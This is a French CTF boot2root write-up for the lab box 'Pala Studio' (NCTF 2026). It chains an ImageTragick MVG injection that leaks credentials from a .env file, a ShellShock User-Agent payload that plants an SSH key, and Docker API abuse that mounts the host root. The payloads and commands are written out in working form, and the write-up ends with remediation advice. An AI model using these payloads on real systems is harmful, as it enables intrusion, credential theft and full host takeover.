---
title: "Pala Studio — ImageTragick, ShellShock et socket Docker (boot2root)"
category: "Boot2Root"
difficulty: "Easy"
ctf: "NCTF 2026"
competition: nctf-2026
date: 2026-11-20
summary: "Deux vieilles CVE web (ImageTragick puis ShellShock) donnent un accès SSH, puis une API Docker exposée en clair avec un utilisateur dans le groupe docker livre root."
tags:
  - boot2root
  - imagetragick
  - shellshock
  - docker
  - cve
lang: fr
---

*NCTF 2026 — write-up de l'équipe **z3n_** (championne nationale du Togo, CERT.tg). Membre : **KERIM Loukouman (3ch0)**.*

## Pala Studio — boot2root (easy)

Atelier d'impression « Pala Studio ». La chaîne enchaîne deux vieilles CVE web (ImageTragick + ShellShock) pour un accès SSH, puis une mauvaise configuration Docker (socket exposé + utilisateur dans le groupe `docker`) pour lire `root.txt`.

```text
ImageMagick (:80)  ──►  fuite /var/www/.env  ──►  creds portail
   CVE-2016-3714                                      │
   (ImageTragick)                                     ▼
                                          ShellShock portail (:8080)  CVE-2014-6271
                                                      │  dépôt clé SSH compte lp
                                                      ▼
                                                 SSH lp (:22)  (groupe docker !)
                                                      ▼
                                        Docker API (:2375)  bind / → cat root.txt
```

## 1. Reconnaissance

9 ports exposés. Fingerprint HTTP :

| Port | Service | Rôle |
|------|---------|------|
| **80** | `pala-orders`, ImageMagick **6.9.3-9 legacy** | kiosque → ImageTragick |
| **8080** | Apache 2.4.57 « Pala Legacy » | portail CGI → ShellShock |
| **22** | OpenSSH | accès `lp` |
| **2375** | Docker Engine API (sans TLS) | escalade finale |
| 3000 / 4848 / 5601 / 8081 / 9090 | Grafana / Payara / Kibana / docs / Prometheus | leurres |

```bash
$ curl -s http://HOST:80/api/version
{"converter":"palaconvert 6.9-3","engine":"ImageMagick 6.9.3-9 (legacy build)", ...}
```

ImageMagick 6.9.3-9 est antérieur au correctif d'ImageTragick → RCE.

## 2. ImageTragick (CVE-2016-3714) → fuite `.env`

Le format MVG permet d'injecter une commande via le pseudo-protocole `url(...)` dans un `fill` :

```text
push graphic-context
fill 'url(https://pala.invalid/|cat /var/www/.env)'
pop graphic-context
```

Envoi sur l'upload (`POST /upload`, JSON `{name, data_b64}`). Le `converter_stdout` renvoie `/var/www/.env` :

```text
PORTAL_USER=printop
PORTAL_PASS=Pr1nt0p!2026
```

## 3. ShellShock (CVE-2014-6271) → clé SSH pour `lp`

Login portail (:8080) avec ces identifiants, puis injection dans l'en-tête `User-Agent` du CGI Apache `/cgi-bin/status.cgi`, qui dépose notre clé publique dans le `authorized_keys` du compte `lp` :

```text
User-Agent: () { :;}; H=$(getent passwd lp | cut -d: -f6); mkdir -p $H/.ssh; \
printf '%s\n' '<CLE_PUBLIQUE>' > $H/.ssh/authorized_keys; chmod 700 $H/.ssh; \
chmod 600 $H/.ssh/authorized_keys; echo $H
```

Home réel renvoyé : `/var/spool/lpd`.

## 4. SSH `lp` — le pivot

```bash
$ ssh -i id_ed25519 lp@HOST
$ id
uid=7(lp) gid=7(lp) groups=7(lp),1000(docker)
```

`lp` appartient au groupe **docker** = root de fait.

## 5. Escalade via l'API Docker (:2375) → `root.txt`

Le daemon Docker écoute en clair sur `127.0.0.1:2375`. On crée un conteneur Alpine qui bind-monte la racine de l'hôte et lit le flag :

```bash
curl -s -X POST http://127.0.0.1:2375/containers/create \
  -H 'Content-Type: application/json' \
  -d '{"Image":"alpine","Binds":["/:/host"],"Cmd":["cat","/host/root/root.txt"]}'
curl -s -X POST http://127.0.0.1:2375/containers/<id>/start
```

> Équivalent : `docker run --rm -v /:/host alpine cat /host/root/root.txt`

Le stdout du conteneur contient le flag `NCTF{REDACTED}`.

## Remédiations
- ImageMagick : mise à jour + `policy.xml` interdisant les coders `url/https/mvg/ephemeral`.
- ShellShock : patcher bash, retirer les CGI historiques.
- Secrets : ne pas stocker les identifiants du portail dans un `.env` lisible par le web.
- Docker : jamais `2375` sans TLS/auth ; aucun utilisateur de service dans le groupe `docker`.
